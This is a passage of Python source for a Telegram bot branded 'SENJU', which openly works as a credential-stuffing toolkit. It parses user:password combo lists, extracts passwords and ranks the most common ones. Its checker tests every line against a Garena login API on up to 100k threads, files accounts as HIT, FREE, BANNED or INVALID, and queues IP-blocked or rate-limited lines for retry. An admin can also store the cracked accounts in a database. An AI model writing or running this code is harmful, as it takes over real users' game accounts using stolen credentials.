            f"Average per line : {avg_chars:.1f}",
            f"Min line length  : {min(len(l) for l in lines) if lines else 0}",
            f"Max line length  : {max(len(l) for l in lines) if lines else 0}",
        ]
        label = f"Character count analysis"

    elif tool_type == "TOOL_WORDCNT":
        words = [w for l in lines for w in l.split()]
        from collections import Counter
        top = Counter(words).most_common(20)
        result = [f"Total words: {len(words):,}", f"Unique words: {len(set(words)):,}", ""] + \
                 [f"  {c:>6} | {w}" for w, c in top]
        label = f"Word count — {len(words):,} total words"

    elif tool_type == "TOOL_REPLACE":
        fmt = context.user_data.get('affix_format', 'OLD|||NEW')
        parts = fmt.split("|||")
        old_str_ = parts[0] if len(parts) >= 1 else ""
        new_str_ = parts[1] if len(parts) >= 2 else ""
        result = [l.replace(old_str_, new_str_) for l in lines]
        label  = f"Replaced '{old_str_}' -> '{new_str_}' in {len(result)} lines"

    elif tool_type == "TOOL_EXTRACT_USER":
        result = [l.split(":")[0] for l in lines if ":" in l]
        label  = f"Extracted {len(result)} usernames"

    elif tool_type == "TOOL_EXTRACT_PASS":
        result = [l.split(":", 1)[1] for l in lines if ":" in l]
        label  = f"Extracted {len(result)} passwords"

    elif tool_type == "TOOL_EXTRACT_EMAIL":
        result = [_re.search(r'[\w.+-]+@[\w-]+\.[\w.-]+', l).group()
                  for l in lines if _re.search(r'[\w.+-]+@[\w-]+\.[\w.-]+', l)]
        label  = f"Extracted {len(result)} emails"

    elif tool_type == "TOOL_EXTRACT_NUM":
        result = []
        for l in lines:
            nums = _re.findall(r'\b\d+\b', l)
            result.extend(nums)
        label = f"Extracted {len(result)} numbers"

    elif tool_type == "TOOL_EXTRACT_URL":
        result = []
        for l in lines:
            urls = _re.findall(r'https?://[^\s"\'<>]+', l)
            result.extend(urls)
        label = f"Extracted {len(result)} URLs"

    elif tool_type == "TOOL_EXTRACT_IP":
        result = []
        for l in lines:
            ips = _re.findall(r'\b(?:\d{1,3}\.){3}\d{1,3}\b', l)
            result.extend(ips)
        label = f"Extracted {len(result)} IP addresses"

    elif tool_type == "TOOL_ADDNUM":
        result = [f"{i+1}. {l}" for i, l in enumerate(lines)]
        label  = f"Added line numbers to {len(result)} lines"

    elif tool_type == "TOOL_RMNUM":
        result = [_re.sub(r'^\d+[.):\s]+', '', l) for l in lines]
        label  = f"Removed line numbers from {len(result)} lines"

    elif tool_type == "TOOL_TRUNCATE":
        max_len = 50
        result  = [l[:max_len] for l in lines]
        label   = f"Truncated to {max_len} chars — {len(result)} lines"

    elif tool_type == "TOOL_PAD":
        max_len = max(len(l) for l in lines) if lines else 0
        result  = [l.ljust(max_len) for l in lines]
        label   = f"Padded to {max_len} chars — {len(result)} lines"

    # ── CRYPTO/ENCODE TOOLS ───────────────────────────────────────────────
    elif tool_type == "TOOL_MD5":
        result = [hashlib.md5(l.encode()).hexdigest() + "  " + l for l in lines]
        label  = f"MD5 hashed {len(result)} lines"

    elif tool_type == "TOOL_SHA1":
        result = [hashlib.sha1(l.encode()).hexdigest() + "  " + l for l in lines]
        label  = f"SHA1 hashed {len(result)} lines"

    elif tool_type == "TOOL_SHA256":
        result = [hashlib.sha256(l.encode()).hexdigest() + "  " + l for l in lines]
        label  = f"SHA256 hashed {len(result)} lines"

    elif tool_type == "TOOL_SHA512":
        result = [hashlib.sha512(l.encode()).hexdigest() + "  " + l for l in lines]
        label  = f"SHA512 hashed {len(result)} lines"

    elif tool_type == "TOOL_B64ENC":
        result = [base64.b64encode(l.encode()).decode() for l in lines]
        label  = f"Base64 encoded {len(result)} lines"

    elif tool_type == "TOOL_B64DEC":
        result = []
        for l in lines:
            try: result.append(base64.b64decode(l.encode() + b"==").decode(errors='replace'))
            except: result.append(f"[DECODE_ERROR] {l}")
        label = f"Base64 decoded {len(result)} lines"

    elif tool_type == "TOOL_HEXENC":
        result = [l.encode().hex() for l in lines]
        label  = f"Hex encoded {len(result)} lines"

    elif tool_type == "TOOL_HEXDEC":
        result = []
        for l in lines:
            try: result.append(bytes.fromhex(l.strip()).decode(errors='replace'))
            except: result.append(f"[DECODE_ERROR] {l}")
        label = f"Hex decoded {len(result)} lines"

    elif tool_type == "TOOL_ROT13":
        import codecs
        result = [codecs.encode(l, 'rot_13') for l in lines]
        label  = f"ROT13 encoded {len(result)} lines"

    elif tool_type == "TOOL_URLENC":
        result = [urllib.parse.quote(l) for l in lines]
        label  = f"URL encoded {len(result)} lines"

    elif tool_type == "TOOL_XOR":
        key = 0x42
        result = []
        for l in lines:
            xored = bytes(b ^ key for b in l.encode())
            result.append(xored.hex())
        label = f"XOR(0x{key:02X}) encrypted {len(result)} lines"

    elif tool_type == "TOOL_CAESAR":
        shift = 13
        def _caesar(s, n):
            out = ""
            for c in s:
                if c.isalpha():
                    base = ord('A') if c.isupper() else ord('a')
                    out += chr((ord(c) - base + n) % 26 + base)
                else:
                    out += c
            return out
        result = [_caesar(l, shift) for l in lines]
        label  = f"Caesar({shift}) cipher {len(result)} lines"

    # ── ADVANCED COMBO TOOLS ──────────────────────────────────────────────
    elif tool_type == "TOOL_COMPARE":
        # Two-file compare: store first file, prompt for second
        prev = context.user_data.get('tool_prev_lines', None)
        if prev is None:
            # First file — store it
            context.user_data['tool_prev_lines'] = lines
            context.user_data['wait_tool_file'] = True  # keep waiting
            await update.message.reply_text(
                f"📂 *File 1 received!* — `{len(lines):,}` lines\n"
                f"📤 Now upload *File 2* to compare:", parse_mode='Markdown')
            return
        # Second file — do comparison
        curr = set(lines); prev_set = set(prev)
        both = sorted(curr & prev_set)
        only_new = sorted(curr - prev_set)
        only_old = sorted(prev_set - curr)
        result = (["=== LINES IN BOTH FILES ==="] + both +
                  ["\n=== ONLY IN FILE 2 (new) ==="] + only_new +
                  ["\n=== ONLY IN FILE 1 (old) ==="] + only_old)
        label = f"Common: {len(both)} | Only new: {len(only_new)} | Only old: {len(only_old)}"
        context.user_data['tool_prev_lines'] = None

    elif tool_type == "TOOL_INTERSECT":
        prev = context.user_data.get('tool_prev_lines', None)
        if prev is None:
            context.user_data['tool_prev_lines'] = lines
            context.user_data['wait_tool_file'] = True
            await update.message.reply_text(
                f"📂 *File 1 received!* — `{len(lines):,}` lines\n"
                f"📤 Now upload *File 2* for intersection:", parse_mode='Markdown')
            return
        result = sorted(set(lines) & set(prev))
        label  = f"Intersect: {len(result)} lines present in BOTH files"
        context.user_data['tool_prev_lines'] = None

    elif tool_type == "TOOL_DIFF":
        prev = context.user_data.get('tool_prev_lines', None)
        if prev is None:
            context.user_data['tool_prev_lines'] = lines
            context.user_data['wait_tool_file'] = True
            await update.message.reply_text(
                f"📂 *File 1 received!* — `{len(lines):,}` lines\n"
                f"📤 Now upload *File 2* for diff:", parse_mode='Markdown')
            return
        curr = set(lines); prev_s = set(prev)
        only_new = sorted(curr - prev_s)
        only_old = sorted(prev_s - curr)
        result = (["=== ONLY IN FILE 2 (new lines) ==="] + only_new +
                  ["\n=== ONLY IN FILE 1 (removed lines) ==="] + only_old)
        label = f"Diff: {len(only_new)} added, {len(only_old)} removed"
        context.user_data['tool_prev_lines'] = None

    elif tool_type == "TOOL_UNION":
        prev = context.user_data.get('tool_prev_lines', None)
        if prev is None:
            context.user_data['tool_prev_lines'] = lines
            context.user_data['wait_tool_file'] = True
            await update.message.reply_text(
                f"📂 *File 1 received!* — `{len(lines):,}` lines\n"
                f"📤 Now upload *File 2* for union:", parse_mode='Markdown')
            return
        result = list(dict.fromkeys(prev + lines))
        label  = f"Union: {len(result)} unique lines combined from both files"
        context.user_data['tool_prev_lines'] = None

    elif tool_type == "TOOL_SAMPLE":
        n_s = context.user_data.get('tool_sample_n', min(100, len(lines)))
        n_s = min(n_s, len(lines))
        result = random.sample(lines, n_s) if n_s > 0 else []
        label  = f"Random sample of {n_s} lines from {len(lines)}"

    elif tool_type == "TOOL_RANGE":
        rng_str = context.user_data.get('tool_range_str', '1-100')
        try:
            parts_r = rng_str.split('-')
            start_r = max(0, int(parts_r[0].strip())-1)
            end_r   = min(len(lines), int(parts_r[1].strip()))
        except:
            start_r, end_r = 0, min(100, len(lines))
        result = lines[start_r:end_r]
        label  = f"Lines {start_r+1}-{end_r} of {len(lines)}"

    elif tool_type == "TOOL_RANDLINE":
        n_rl = context.user_data.get('tool_sample_n', min(10, len(lines)))
        n_rl = min(n_rl, len(lines))
        result = random.sample(lines, n_rl) if n_rl > 0 else []
        label  = f"Random {n_rl} lines picked from {len(lines)}"

    # ── FORMAT TOOLS ──────────────────────────────────────────────────────
    elif tool_type == "TOOL_COL2TAB":
        result = [l.replace(":", "\t") for l in lines]
        label  = f"Replaced : with TAB in {len(result)} lines"

    elif tool_type == "TOOL_TAB2COL":
        result = [l.replace("\t", ":") for l in lines]
        label  = f"Replaced TAB with : in {len(result)} lines"

    elif tool_type == "TOOL_SEMICOL":
        result = []
        for l in lines:
            result.extend(l.split(";"))
        result = [r.strip() for r in result if r.strip()]
        label  = f"Split by semicolon — {len(result)} lines"

    elif tool_type == "TOOL_PIPE":
        result = []
        for l in lines:
            result.extend(l.split("|"))
        result = [r.strip() for r in result if r.strip()]
        label  = f"Split by pipe — {len(result)} lines"

    elif tool_type == "TOOL_CSV2COMBO":
        result = []
        for l in lines:
            parts = l.split(",")
            if len(parts) >= 2:
                result.append(f"{parts[0].strip()}:{parts[1].strip()}")
        label = f"CSV to combo: {len(result)} converted"

    elif tool_type == "TOOL_COMBO2CSV":
        result = [l.replace(":", ",", 1) for l in lines if ":" in l]
        label  = f"Combo to CSV: {len(result)} converted"

    elif tool_type == "TOOL_JSON":
        result = []
        for l in lines:
            try:
                obj = json.loads(l)
                if isinstance(obj, dict):
                    u = obj.get("user") or obj.get("username") or obj.get("email") or ""
                    p = obj.get("pass") or obj.get("password") or ""
                    if u and p: result.append(f"{u}:{p}")
                    else: result.append(str(obj))
            except: result.append(l)
        label = f"JSON extracted {len(result)} records"

    elif tool_type == "TOOL_XML":
        result = []
        for l in lines:
            fields = _re.findall(r'<[^>]+>([^<]+)</', l)
            if fields: result.append(":".join(fields[:2]))
            else: result.append(l)
        label = f"XML extracted {len(result)} records"

    # ── STATS/ANALYSIS TOOLS ──────────────────────────────────────────────
    elif tool_type == "TOOL_PASSSTRENGTH":
        from collections import Counter
        buckets = {"VERY_WEAK": [], "WEAK": [], "MEDIUM": [], "STRONG": [], "VERY_STRONG": []}
        for l in lines:
            if ":" in l:
                p = l.split(":", 1)[1]
                score = 0
                if len(p) >= 8: score += 1
                if len(p) >= 12: score += 1
                if _re.search(r'[A-Z]', p): score += 1
                if _re.search(r'[0-9]', p): score += 1
                if _re.search(r'[!@#$%^&*()_+\-=]', p): score += 1
                lvl = ["VERY_WEAK","WEAK","MEDIUM","STRONG","VERY_STRONG"][score]
                buckets[lvl].append(l)
        result = [f"PASS STRENGTH ANALYSIS - {len(lines)} accounts"]
        for k, v in buckets.items():
            pct = len(v)/len(lines)*100 if lines else 0
            result.append(f"  {k:<12}: {len(v):>6,} ({pct:.1f}%)")
        label = "Password strength analysis"

    elif tool_type == "TOOL_EMAILVAL":
        valid_emails   = [l for l in lines if _re.match(r'^[\w.+-]+@[\w-]+\.[\w.-]+$', l.strip())]
        invalid_emails = [l for l in lines if l not in valid_emails]
        result = (["=== VALID EMAILS ==="] + valid_emails +
                  ["", "=== INVALID ==="] + invalid_emails[:100])
        label  = f"Valid: {len(valid_emails)} | Invalid: {len(invalid_emails)}"

    elif tool_type == "TOOL_AUDIT":
        has_colon    = [l for l in lines if ":" in l]
        has_email    = [l for l in lines if "@" in l.split(":")[0]]
        has_long_pw  = [l for l in lines if ":" in l and len(l.split(":",1)[1]) >= 8]
        has_short_pw = [l for l in lines if ":" in l and len(l.split(":",1)[1]) < 8]
        result = [
            f"ACCOUNT AUDIT - {len(lines)} total lines",
            f"",
            f"  Valid format (has :)    : {len(has_colon):,} ({len(has_colon)/len(lines)*100:.1f}%)",
            f"  Email accounts          : {len(has_email):,}",
            f"  Pass length >= 8        : {len(has_long_pw):,}",
            f"  Pass length < 8 (weak)  : {len(has_short_pw):,}",
            f"  Total unique            : {len(set(lines)):,}",
            f"  Duplicates              : {len(lines)-len(set(lines)):,}",
        ]
        label = "Account audit report"

    elif tool_type == "TOOL_LEAKCHECK":
        common_pws = {"123456","password","123456789","12345678","12345","1234567","qwerty","abc123"}
        leaked = [l for l in lines if ":" in l and l.split(":",1)[1].lower() in common_pws]
        safe   = [l for l in lines if l not in leaked]
        result = (["=== LEAKED/COMMON PASSWORD ACCOUNTS ==="] + leaked +
                  ["", "=== SAFER ACCOUNTS ==="] + safe[:500])
        label  = f"Leaked: {len(leaked)} | Safer: {len(safe)}"

    elif tool_type == "TOOL_TOPDOM":
        from collections import Counter
        domains = []
        for l in lines:
            m = _re.search(r'@([\w.-]+)', l)
            if m: domains.append(m.group(1).lower())
        top = Counter(domains).most_common(20)
        result = [f"TOP DOMAINS BY COUNT", ""] + [f"  {c:>8,} | {d}" for d, c in top]
        label  = f"Top domains analysis — {len(domains)} emails found"

    elif tool_type == "TOOL_TOPPASS":
        from collections import Counter
        pws = [l.split(":",1)[1] for l in lines if ":" in l]
        top = Counter(pws).most_common(50)
        result = [f"TOP PASSWORDS BY FREQUENCY", ""] + [f"  {c:>8,} | {p}" for p, c in top]
        label  = f"Top passwords — {len(pws)} passwords analyzed"

    elif tool_type == "TOOL_TOPUSER":
        from collections import Counter
        users = [l.split(":")[0] for l in lines if ":" in l]
        top   = Counter(users).most_common(50)
        result = [f"TOP USERNAMES BY FREQUENCY", ""] + [f"  {c:>8,} | {u}" for u, c in top]
        label  = f"Top usernames — {len(users)} analyzed"

    elif tool_type == "TOOL_HEATMAP":
        from collections import Counter
        lengths = Counter(len(l) for l in lines)
        result = [f"LINE LENGTH DISTRIBUTION", ""] + \
                 [f"  Length {k:>4}: {v:>8,} lines {'#'*min(v//max(lengths.values(),1)*40+1, 40)}"
                  for k, v in sorted(lengths.items())]
        label = "Line length heatmap"

    # ── MISC TOOLS ────────────────────────────────────────────────────────
    elif tool_type == "TOOL_UUID":
        import uuid as _uuid
        n = min(len(lines), 10000) if lines else 100
        result = [str(_uuid.uuid4()) for _ in range(n)]
        label  = f"Generated {n} UUIDs"

    elif tool_type == "TOOL_FILESIZE":
        total_bytes = sum(len(l.encode()) for l in lines)
        result = [
            f"FILE SIZE ESTIMATE",
            f"  Lines  : {len(lines):,}",
            f"  Bytes  : {total_bytes:,}",
            f"  KB     : {total_bytes/1024:.2f}",
            f"  MB     : {total_bytes/1048576:.4f}",
            f"  Avg/line: {total_bytes/len(lines):.1f} bytes" if lines else "  Avg/line: 0",
        ]
        label = "File size estimate"

    elif tool_type == "TOOL_BATCHB64":
        result = [base64.b64encode(l.encode()).decode() for l in lines]
        label  = f"Batch Base64 encoded {len(result)} lines"

    elif tool_type == "TOOL_BATCHMD5":
        result = [hashlib.md5(l.encode()).hexdigest() for l in lines]
        label  = f"Batch MD5 hashed {len(result)} lines"

    elif tool_type == "TOOL_WRAP":
        width  = 80
        result = []
        for l in lines:
            while len(l) > width:
                result.append(l[:width])
                l = l[width:]
            result.append(l)
        label = f"Wrapped at {width} chars — {len(result)} lines"

    elif tool_type == "TOOL_COMMENT":
        result = [f"# {l}" for l in lines]
        label  = f"Added # comment to {len(result)} lines"

    elif tool_type == "TOOL_GARENA_UID":
        result = []
        for l in lines:
            uid_m = _re.search(r'\b\d{8,12}\b', l)
            if uid_m:
                result.append(f"UID: {uid_m.group()} | Line: {l}")
        if not result: result = ["No Garena UIDs found in file"]
        label = f"Extracted {len(result)} Garena UIDs"

    else:
        result = lines
        label  = tool_name

    SEP = "=" * 60
    now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    hdr = (f"{SEP}\n  SENJU {tool_name}\n  {label}\n"
           f"  Total: {len(result) if isinstance(result, list) else 0:,}\n  Date: {now}\n"
           f"  @SenJUModz\n{SEP}\n\n")
    content = hdr + "\n".join(str(x) for x in result)
    f_obj   = io.BytesIO(content.encode())
    f_obj.name = f"SENJU_{tool_name}_{len(result)}.txt"

    await update.message.reply_document(document=f_obj, caption=(
            f"✅ *{tool_name} DONE*\n{DIV2}\n"
            f"📄 Input: `{len(lines):,}` | Output: `{len(result):,}`\n"
            f"📝 {label}"
        ))
    # Auto-show menu — no /start needed
    await send_menu_after(update.message, update.effective_user.id)

# ╔══════════════════════════════════════════════════════════════╗
# ║            FILE HANDLER — MULTI-PURPOSE                     ║
# ╚══════════════════════════════════════════════════════════════╝
async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        await _handle_document_inner(update, context)
    except Exception as _hd_ex:
        try:
            print(f"⚠️  [DOC-HANDLER] Caught: {type(_hd_ex).__name__}: {_hd_ex}")
        except Exception:
            pass

async def _handle_document_inner(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if MAINTENANCE_MODE and not is_admin(uid): return

    # ── BOT HOSTING — .py file upload (admin only, checked before auth) ──
    if is_admin(uid) and context.user_data.get('wait_host_upload'):
        handled = await _handle_host_file_upload(update, context, uid)
        if handled: return

    if not is_user_valid(uid):
        await update.message.reply_text(f"🔑 Login required. Contact {FEEDBACK_TAG}"); return

    # ── COMBO TOOL — accept .txt file upload ──────────────────────────────
    if context.user_data.get('wait_combo_input'):
        doc = update.message.document
        if doc and (doc.file_name or '').lower().endswith('.txt'):
            await update.message.reply_text("📥 Reading file...")
            file = await context.bot.get_file(doc.file_id)
            buf = io.BytesIO()
            await file.download_to_memory(buf)
            buf.seek(0)
            text = buf.read().decode('utf-8', errors='ignore')
            await _process_combo_input(text, update, context, uid)
            return

    doc = update.message.document
    fname_lower = (doc.file_name or "").lower() if doc else ""
    # Accept .txt for most tools; also .py for decrypt/encode
    wait_tool_local = context.user_data.get('wait_tool_file', False)
    tool_type_local = context.user_data.get('tool_type', '')
    allows_py = tool_type_local in ('TOOL_DECRYPT', 'TOOL_ENCODE')
    if not doc or not (fname_lower.endswith(".txt") or (allows_py and fname_lower.endswith(".py"))):
        await update.message.reply_text("❌ Please send a valid `.txt` or `.py` file."); return

    # ── Determine what we're doing with this file ─────────────────────────
    wait_adddb    = context.user_data.get('wait_adddb', False)
    wait_checker  = context.user_data.get('wait_checker', False)
    wait_tool     = context.user_data.get('wait_tool_file', False)

    # ── ADD TO DATABASE ────────────────────────────────────────────────────
    if wait_adddb:
        if not is_admin(uid):
            await update.message.reply_text("🔒 Admin only."); return

        game = context.user_data.get('adddb_game', 'GENERAL')
        loading = await update.message.reply_text(
            f"📥 *Streaming file into database...*\n_Game: {game}_",
            parse_mode='Markdown')

        file  = await context.bot.get_file(doc.file_id)
        buf   = io.BytesIO()
        await file.download_to_memory(buf)
        buf.seek(0)

        t0 = time.perf_counter()
        loop = asyncio.get_event_loop()
        count = await loop.run_in_executor(
            None, lambda: _acct_db.add_accounts_stream(buf, game=game))
        t1 = time.perf_counter()

        st = _acct_db.stats()
        await loading.edit_text(
            f"╔══════════════════════════╗\n║  ✅  FILE ADDED TO DB\n╚══════════════════════════╝\n{DIV2}\n"
            f"🎮 Game tag: `{game}`\n"
            f"➕ Added: `{count:,}` accounts\n"
            f"📊 DB Total: `{st['total']:,}`\n"
            f"✅ Unused: `{st['unused']:,}`\n"
            f"⚡ Speed: `{(t1-t0)*1000:.0f}ms`\n{DIV2}\n"
            f"💾 DB Size: `{fmt_size(st['db_size'])}`",
            parse_mode='Markdown')
        context.user_data['wait_adddb'] = False
        return

    # ── FILE TOOLS (SPLIT/CLEAN/ETC) ──────────────────────────────────────
    if wait_tool:
        tool_type = context.user_data.get('tool_type', 'TOOL_CLEAN')
        loading   = await update.message.reply_text(
            f"⚡ *Processing file...*", parse_mode='Markdown')
        file = await context.bot.get_file(doc.file_id)
        buf  = io.BytesIO()
        await file.download_to_memory(buf)
        buf.seek(0)
        lines = [l.strip() for l in buf.read().decode(errors='ignore').splitlines()
                 if l.strip()][:500_000]
        await loading.delete()
        await process_tool_file(update, context, lines, tool_type)
        if tool_type != "TOOL_MERGE":
            context.user_data['wait_tool_file'] = False
        return

    # ── TXT CHECKER ───────────────────────────────────────────────────────
    if not wait_checker:
        await update.message.reply_text(
            "❓ Select an action from menu first.\n/start to open menu."); return

    chk_type = context.user_data.get('checker_type', 'ACCOUNT')
    game     = context.user_data.get('checker_game', 'MLBB')

    loading_msg = await update.message.reply_text(
        "⚡ *Downloading file...*", parse_mode='Markdown')

    file = await context.bot.get_file(doc.file_id)
    buf  = io.BytesIO()
    await file.download_to_memory(buf)
    buf.seek(0)
    raw_lines = buf.read().decode(errors='ignore').splitlines()
    raw_lines = [l.strip() for l in raw_lines if l.strip()]
    # Unlimited lines — stream in chunks to stay memory safe
    # Admin: 100k threads / User: 1k threads — both unlimited lines
    total = len(raw_lines)

    if total == 0:
        await loading_msg.edit_text("❌ File is empty or unreadable.")
        context.user_data['wait_checker'] = False; return

    wk = CHECKER_MAX_WORKERS_ADMIN if is_admin(uid) else CHECKER_MAX_WORKERS
    await loading_msg.edit_text(
        f"⚡ *Checking {total:,} lines...*\n"
        f"_🔥 {wk} threads · Real Garena API · Bot stays active!_",
        parse_mode='Markdown')

    t_start = time.perf_counter()

    hits  = []; frees = []; bads = []; errors = []
    hit_clean = []; hit_banned = []; free_clean = []; free_banned = []
    by_game = {}

    def _ensure_game(g):
        if g not in by_game:
            by_game[g] = {"hit_clean":[],"hit_banned":[],"free_clean":[],"free_banned":[],"invalid":[]}

    real_results_by_line = {}

    # ── Always use real checker — no line-count cap ──────────────────────
    is_admin_user = is_admin(uid)
    workers = CHECKER_MAX_WORKERS_ADMIN if is_admin_user else CHECKER_MAX_WORKERS
    use_real_checker = _CHECKER_DEPS_OK  # always real if deps available

    if use_real_checker:
        await loading_msg.edit_text(
            f"🌐 *Real API Check* — {total:,} lines\n"
            f"_⚡ {workers} threads · Garena API · Bot stays active_",
            parse_mode='Markdown')

        # Live progress updater
        progress_msgs = []
        async def _update_progress(checked, ttl, summary):
            try:
                pct = checked / ttl * 100 if ttl else 0
                bar = "█" * int(pct / 5) + "░" * (20 - int(pct / 5))
                txt = (f"⚡ *Checking...* {checked}/{ttl} ({pct:.1f}%)\n"
                       f"`{bar}`\n\n{summary}")
                await loading_msg.edit_text(txt, parse_mode='Markdown')
            except Exception:
                pass

        loop = asyncio.get_event_loop()
        # Wrap async callback into sync for thread executor
        _cb_queue = []
        def _sync_cb(checked, ttl, summary):
            _cb_queue.append((checked, ttl, summary))

        real_results = await loop.run_in_executor(
            None, lambda: run_real_checker(raw_lines, max_workers=workers,
                                           progress_cb=_sync_cb))
        # Flush any queued progress update
        if _cb_queue:
            last = _cb_queue[-1]
            try:
                await loading_msg.edit_text(
                    f"✅ *Check complete* {last[0]}/{last[1]}\n\n{last[2]}",
                    parse_mode='Markdown')
            except Exception:
                pass

        for r in real_results["all_results"]:
            real_results_by_line[r["line"]] = r
    else:
        real_results = {"hits":[],"frees":[],"bads":[],"errors":[],"all_results":[]}

    for line in raw_lines:
        detected_game = detect_account_type(line)
        bucket_game = game if (game != "AUTO" and detected_game in ("GENERAL","EMAIL_ACCOUNT")) else detected_game
        _ensure_game(bucket_game)

        real_r = real_results_by_line.get(line)

        if real_r:
            status    = real_r["status"]
            is_banned = not real_r["is_clean"]
            if status == "BAD":
                bads.append(line); by_game[bucket_game]["invalid"].append(line); continue
            if status == "ERROR":
                errors.append(line); continue  # errors go to RETRY file, not INVALID
            if status == "HIT":
                hits.append(line)
                if is_banned: hit_banned.append(line); by_game[bucket_game]["hit_banned"].append(line)
                else:         hit_clean.append(line);  by_game[bucket_game]["hit_clean"].append(line)
            else:
                frees.append(line)
                if is_banned: free_banned.append(line); by_game[bucket_game]["free_banned"].append(line)
                else:         free_clean.append(line);  by_game[bucket_game]["free_clean"].append(line)
        else:
            # No real result (deps missing / error) — mark invalid
            bads.append(line)
            by_game[bucket_game]["invalid"].append(line)

    t_end       = time.perf_counter()
    elapsed     = (t_end - t_start) * 1000
    ms_per      = elapsed / total if total else 0
    hit_rate    = (len(hits) / total * 100) if total else 0
    valid_total = len(hits) + len(frees)
    check_mode  = f"🌐 Real API ({workers}T)" if use_real_checker else "⛔ Deps Missing"

    await loading_msg.edit_text("📦 *Building ZIP...*", parse_mode='Markdown')

    SEP     = "=" * 56
    now_str = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    footer  = f"\nGenerated by SENJU VIP GENERATOR | @SenJUModz | t.me/SenjUChannel\n{SEP}"

    def file_header(label, count, game_label=""):
        g = f"  Game     : {game_label}\n" if game_label else ""
        return (f"{SEP}\n  SENJU VIP GENERATOR\n  Category : {label}\n{g}"
                f"  Total    : {count}\n  Date     : {now_str}\n"
                f"  @SenJUModz  |  t.me/SenjUChannel\n{SEP}\n\n")

    zip_files = {}

    # ── PREMIUM.txt — Only real valid/HIT accounts ────────────────────────
    premium_lines = hit_clean + hit_banned  # Only true HITs = premium
    if premium_lines:
        c = file_header("PREMIUM — REAL HIT ACCOUNTS", len(premium_lines))
        c += "\n".join(premium_lines) + footer
        zip_files["PREMIUM.txt"] = c

    # ── INVALID.txt — ONLY wrong password / account not found ─────────────
    # These are 100% confirmed bad: prelogin returned no v1/v2 OR login returned no sso
    _DEFINITE_BAD_MSGS = {
        "wrong password",
        "account not found",
        "account not found (prelogin no data)",
        "invalid format",
    }
    _NETWORK_MSGS = {
        "ip_blocked", "rate_limited", "max retries",
        "no init data", "403 on init", "session expired",
        "connection", "timeout", "timed out", "refused",
        "network", "ssl", "proxy",
    }
    true_invalid = []
    retry_needed = []
    for l in bads:
        err = real_results_by_line.get(l, {}).get("error_msg", "").lower().strip()
        # Check if it's a definite bad (wrong pass / not found)
        is_definite_bad = any(msg in err for msg in _DEFINITE_BAD_MSGS)
        is_network      = any(msg in err for msg in _NETWORK_MSGS)
        if is_definite_bad and not is_network:
            true_invalid.append(l)
        else:
            retry_needed.append(l)

    # Also add ERROR status lines to retry (not to invalid)
    for l in errors:
        if l not in retry_needed:
            retry_needed.append(l)

    if true_invalid:
        c = file_header("INVALID — WRONG PASSWORD / ACCOUNT NOT FOUND", len(true_invalid))
        c += "\n".join(true_invalid) + footer
        zip_files["INVALID.txt"] = c
    if retry_needed:
        c = file_header("RETRY — IP/NETWORK ERROR (re-check these)", len(retry_needed))
        c += "\n".join(retry_needed) + footer
        zip_files["RETRY_NETWORK_ERROR.txt"] = c

    if hits or frees:
        all_valid = hits + frees
        c = file_header(f"ALL VALID ACCOUNTS", len(all_valid))
        c += "\n".join(all_valid) + footer
        zip_files["00_ALL_VALID_COMBINED.txt"] = c

    if hit_clean:
        c = build_info_txt(hit_clean, game if game != "AUTO" else "MIXED", "HITS — CLEAN (No Ban)", real_data=real_results_by_line)
        zip_files["01_HITS_CLEAN_WITH_INFO.txt"] = c

    if hit_banned:
        c = build_info_txt(hit_banned, game if game != "AUTO" else "MIXED", "HITS — BANNED", real_data=real_results_by_line)
        zip_files["02_HITS_BANNED_WITH_INFO.txt"] = c

    if free_clean:
        c = build_info_txt(free_clean, game if game != "AUTO" else "MIXED", "FREE — CLEAN (No Ban)", real_data=real_results_by_line)
        zip_files["03_FREE_CLEAN_WITH_INFO.txt"] = c

    if free_banned:
        c = build_info_txt(free_banned, game if game != "AUTO" else "MIXED", "FREE — BANNED", real_data=real_results_by_line)
        zip_files["04_FREE_BANNED_WITH_INFO.txt"] = c


    # (INVALID.txt already added above in PREMIUM/INVALID section)

    for g_label, buckets in sorted(by_game.items()):
        g_total = sum(len(v) for v in buckets.values())
        if g_total == 0: continue
        icon   = GAME_ICONS.get(g_label, "🎮")
        prefix = f"GAMES/{g_label}/"
        if buckets["hit_clean"]:
            c = build_info_txt(buckets["hit_clean"], g_label, f"{icon} {g_label} — HITS CLEAN (No Ban)")
            zip_files[f"{prefix}01_{g_label}_HITS_CLEAN.txt"] = c
        if buckets["hit_banned"]:
            c = build_info_txt(buckets["hit_banned"], g_label, f"{icon} {g_label} — HITS BANNED")
            zip_files[f"{prefix}02_{g_label}_HITS_BANNED.txt"] = c
        if buckets["free_clean"]:
            c = build_info_txt(buckets["free_clean"], g_label, f"{icon} {g_label} — FREE CLEAN (No Ban)")
            zip_files[f"{prefix}03_{g_label}_FREE_CLEAN.txt"] = c
        if buckets["free_banned"]:
            c = build_info_txt(buckets["free_banned"], g_label, f"{icon} {g_label} — FREE BANNED")
            zip_files[f"{prefix}04_{g_label}_FREE_BANNED.txt"] = c
        if buckets["invalid"]:
            c = file_header(f"{icon} {g_label} — INVALID", len(buckets["invalid"]), g_label)
            c += "\n".join(buckets["invalid"]) + footer
            zip_files[f"{prefix}05_{g_label}_INVALID.txt"] = c
        g_all_valid = (buckets["hit_clean"]+buckets["hit_banned"]+buckets["free_clean"]+buckets["free_banned"])
        if g_all_valid:
            c = file_header(f"{icon} {g_label} — ALL VALID", len(g_all_valid), g_label)
            c += "\n".join(g_all_valid) + footer
            zip_files[f"{prefix}00_{g_label}_ALL_VALID.txt"] = c

    game_summary_lines = []
    for g_label, buckets in sorted(by_game.items()):
        g_hc=len(buckets["hit_clean"]); g_hb=len(buckets["hit_banned"])
        g_fc=len(buckets["free_clean"]); g_fb=len(buckets["free_banned"]); g_inv=len(buckets["invalid"])
        g_tot = g_hc+g_hb+g_fc+g_fb+g_inv
        icon  = GAME_ICONS.get(g_label, "🎮")
        game_summary_lines.append(
            f"  {icon} {g_label:<18} Total:{g_tot:>6} | "
            f"HitsClean:{g_hc:>5} | HitsBan:{g_hb:>5} | "
            f"FreeClean:{g_fc:>5} | FreeBan:{g_fb:>5} | Invalid:{g_inv:>5}")

    readme = (
        f"{SEP}\n  SENJU CHECKER — ZIP RESULTS INDEX\n  Date: {now_str}\n"
        f"  @SenJUModz  |  t.me/SenjUChannel\n{SEP}\n\n"
